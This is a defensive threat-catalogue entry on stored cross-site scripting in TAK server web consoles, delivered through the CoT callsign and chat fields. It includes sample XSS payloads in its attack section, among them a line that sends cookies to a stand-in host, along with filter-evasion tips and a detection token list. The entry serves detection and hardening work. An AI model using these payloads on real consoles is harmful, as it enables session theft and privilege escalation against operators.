---
id: TAK-PRV-002
title: Callsign Stored XSS
tactic: Privilege Escalation / Credential Access
status: observed
coverage: both
position: P1
components: [FreeTAKServer, FTS-UI, OpenTAKServer, web-admin-console, CoT-detail-contact]
civ_tooling: true
tooling: [pytak, takproto, node-CoT, curl, ATAK-CIV]
detectability: high
references:
  - "[FreeTAKServer CVE-2022-25507 (NVD)](https://nvd.nist.gov/vuln/detail/CVE-2022-25507)"
  - "[FreeTAKServer issue #293 (path traversal -> RCE)](https://github.com/FreeTAKTeam/FreeTakServer/issues/293)"
  - "[CoT Base-Event Schema XSD](https://github.com/deptofdefense/AndroidTacticalAssaultKit-CIV/blob/main/takcot/mitre/CoT%20Base-Event%20Schema%20%20(PUBLIC%20RELEASE).xsd)"
  - "[OpenTAKServer security/Marti/Mission docs](https://docs.opentakserver.io/security.html)"
  - "[node-CoT type catalog](https://github.com/dfpc-coe/node-CoT)"
---
# TAK-PRV-002 — Callsign Stored XSS

## Summary
An adversary sets a `callsign` (or other free-text `detail` field) to a string containing HTML/JavaScript. The server persists the value verbatim and a web admin console — historically the FreeTAKServer UI (CVE-2022-25507) — renders it without output encoding, so the script executes inside the browser session of every operator who loads the affected view. The effect on the Common Operating Picture is that a single rogue contact silently turns the operator's own console into the attacker's foothold: session tokens and CSRF-protected admin actions (create user, change role, push a data package) execute under the victim's authority. This is privilege escalation from an ordinary authenticated client (P1) to whatever the viewing operator can do, because the malicious data rides a normal, expected CoT field.

## Preconditions / Required access
- **P1** — a valid enrolled client cert / authenticated CoT writer; no special role. Any participant who can publish a Position Location Information (PLI) atom or a GeoChat message can carry the payload.
- A web admin/operator console that renders the `callsign` (or `remarks`/chat text) into HTML without contextual output encoding. The reference case is the FreeTAKServer UI; any home-grown OpenTAKServer/Marti dashboard that does the same is in scope.
- A privileged operator must subsequently view the list/map/chat panel that displays the attacker-controlled string. No interaction beyond loading the page is required (stored, not reflected).

## Attack
TAK's trust model treats `callsign`, `remarks`, and chat bodies as **sender-asserted free text** — they are not bound to the client cert and carry no character-class constraints in the Base-Event schema (`detail/contact/@callsign` is an unconstrained string). The server is a relay and persistence layer; sanitization is assumed to live "somewhere else." When the rendering surface is an HTML console that string-concatenates the callsign into the DOM (`innerHTML`, an unescaped template, a non-auto-escaping templating mode), the field becomes a stored XSS sink. The abused trust assumption is **"CoT free-text fields are inert display data."** They are not — they are attacker-controlled bytes that reach a privileged browser.

The payload travels on a normal CoT event over the 8089 TLS stream (or 8087 TCP / mesh), so it blends with legitimate traffic. Common vectors:
- A PLI atom (`a-f-G-U-C`) whose `contact/@callsign` is the payload.
- A GeoChat (`b-t-f`) whose `senderCallsign` or chat body is the payload.
- The device/platform strings in `takv` or a `remarks` block, if the console renders those.

Encoded and broken-tag variants defeat naive substring filters: `<img src=x onerror=...>`, `<svg onload=...>`, `javascript:` URLs, HTML entities (`&#60;script&#62;`), and split/case-mixed tags. Because last-write-wins on a `uid`, the attacker can also keep a benign callsign on the map and flip to the payload only at a chosen time, then flip back, minimizing the window an analyst sees on the wire.

### Illustrative artifact (lab-only, fabricated)
PLI atom carrying the payload in `callsign` (fake values only):

```xml
<event version="2.0" uid="GHOST-1138" type="a-f-G-U-C"
       time="2026-06-20T12:00:00Z" start="2026-06-20T12:00:00Z"
       stale="2026-06-20T12:05:00Z" how="m-g">
  <point lat="12.3456" lon="-98.7654" hae="0.0" ce="9999999.0" le="9999999.0"/>
  <detail>
    <contact callsign="LAB-ALPHA&quot;&gt;&lt;img src=x onerror=alert(document.domain)&gt;"
             endpoint="*:-1:stcp"/>
    <__group name="Cyan" role="Team Member"/>
    <takv device="ANDROID-deadbeef" platform="ATAK-CIV" version="0.0-LAB"/>
  </detail>
</event>
```

Equivalent free-text injection landing in a stored DB row via a Marti/REST write (fabricated host/path):

```http
POST /Marti/api/cot HTTP/1.1
Host: lab-takserver.invalid:8080
Content-Type: application/xml

<event uid="GHOST-1138" type="b-t-f" ...>
  <detail><__chat senderCallsign="LAB-ALPHA&lt;svg onload=fetch('//beacon.invalid/?c='+document.cookie)&gt;"
                  id="GeoChat.GHOST-1138"/></detail>
</event>
```

## Observable artifacts
On the wire and in storage the payload is conspicuous because legitimate callsigns are short, printable, mostly `[A-Za-z0-9_-]`:
- **CoT stream / DB rows**: `callsign`, `senderCallsign`, `remarks`, or chat text containing `<`, `>`, `"`, `'`, `=`, `(`, `)`, `/`, or the literals `<script`, `onerror=`, `onload=`, `javascript:`, `document.cookie`, `fetch(`, `eval(`, plus HTML-entity (`&#`, `&lt;`, `&gt;`) and URL-encoded (`%3C`, `%3E`) variants. The OpenTAKServer relational store (`cot`/`euds`/`points` tables) and `takserver-messaging.log` retain the raw value.
- **Length / character-class anomaly**: callsign far longer than the historical norm for that `uid`/cert, or containing characters never before seen from any cert.
- **Operator-host network egress** *after* console load: outbound HTTP(S) beacons (cookie/token exfil) or unexpected POSTs to the admin API from an operator workstation that normally only renders. This is the highest-value cross-source signal.
- **CSP violation reports** (if the console ships a Content-Security-Policy with `report-uri`/`report-to`): inline-script or connect-src violations fire the instant the payload renders.
- **Admin-API audit**: privileged actions (user create, role change, package push) originating from an operator session at a time correlated with that operator opening the contact/chat panel — actions the operator did not intend.
- **`takserver-api.log` / FTS UI logs**: the write that introduced the payload, attributable to the publishing cert CN.

## Detection (conceptual)
Two complementary layers. **Content inspection** at ingest/storage: scan every CoT free-text field destined for the UI for markup/script indicators, normalizing encodings first so entity- and percent-encoded variants are caught. **Behavioral confirmation** at the operator host: an XSS that fires produces egress or privileged actions that a render-only console should never generate. Tie both to the **Cert<->callsign/UID/group binding** theme (a payload-bearing callsign is, by definition, outside the historical character set owned by that cert CN) and **Rate/volume anomalies** for the burst that often accompanies a probing attacker.

```
# Layer 1: ingest-time content scan (conceptual)
DANGEROUS = [ "<", ">", "script", "onerror=", "onload=", "javascript:",
              "document.cookie", "fetch(", "eval(", "<img", "<svg" ]
on cot_event(e):
    for field in [ e.callsign, e.senderCallsign, e.remarks, e.chat_text,
                   e.takv.device, e.takv.platform ]:
        norm = html_entity_decode(url_decode(field))
        if any(tok in norm.lower() for tok in DANGEROUS)
           or charclass(norm) not in ALLOWED_CALLSIGN_CHARSET
           or len(norm) > p99_len_for(e.cert_cn):
            alert("CoT free-text markup/script", uid=e.uid, cert=e.cert_cn,
                  field=field, raw=field)

# Layer 2: behavioral confirmation on operator host
on operator_console_load(op, view) and within(window=60s):
    if op.host emits unexpected_egress() or privileged_api_call(op.session):
        if recently_rendered_payload(view):   # correlate with Layer 1 hit
            alert("probable XSS execution", operator=op, view=view)

# Layer 3: CSP telemetry (if deployed)
on csp_report(r):
    if r.violated_directive in {"script-src","connect-src"}:
        alert("CSP violation on operator console", report=r)
```

**Confounders / false positives:** legitimate callsigns and remarks occasionally contain `<`, `>`, `&`, or quotes (unit designators, sensor strings, ampersands in team names); `remarks` is genuinely free-form and may include URLs or angle brackets. Tune the dangerous-token list to combinations (tag-open *plus* an event handler or `javascript:`) rather than single characters, and treat single-character hits as low-severity enrichment, not a page. Behavioral Layer 2 has near-zero false positives on a render-only console but can be noisy if operators also legitimately drive the admin API from the same host.

## Mitigations / hardening
- **Contextual output encoding** at the rendering surface — HTML-escape every CoT-derived string before DOM insertion; never use `innerHTML`/string-concatenation templates for sender-controlled values. This is the actual fix (and what CVE-2022-25507 required).
- **Content-Security-Policy** on the admin console: disallow inline script (`script-src 'self'`), restrict `connect-src`, and set `report-uri` so executions become telemetry.
- **Input validation / allow-list** on callsign at ingest (printable, bounded length, restricted charset) per the schema's intent; reject or quarantine markup.
- **Patch / replace vulnerable consoles** — upgrade past CVE-2022-25507; audit any home-grown OpenTAKServer/Marti dashboard for unescaped sinks.
- **HttpOnly + SameSite cookies** and short-lived session tokens to blunt token theft; require re-auth for sensitive admin actions.
- **Keep the `marti_data_access_audit_log` enabled** — its silent disabling is itself an anti-forensics signal (see TAK-AF themes).

## Notes & open questions
- Sibling to the same field-trust failure exploited elsewhere: relates to [TAK-DEC-001](../TAK-DEC-001-callsign-uid-impersonation/) (callsign / UID / group impersonation via sender-asserted fields) and to [TAK-IMP-005](../TAK-IMP-005-forced-marker-removal/) delete/force-removal abuse (`t-x-d-d`). The common root is that `callsign`/`uid`/`remarks` are not bound to the cert.
- Open question: how many third-party WinTAK/web dashboards in the civilian ecosystem render `remarks` or `takv` strings unescaped? The CVE is on FTS UI, but the sink pattern is plausibly broader.
- Open question: ATAK-CIV's own map renders callsigns as text, not HTML — so the high-value targets are *web* consoles. Worth cataloguing which civilian web UIs auto-escape by default (modern framework) versus those that do not.
- Encoding-evasion arms race: a token list will always lag novel obfuscation. Pair it with the structural check (any markup at all in a callsign is anomalous) rather than relying on signature coverage.
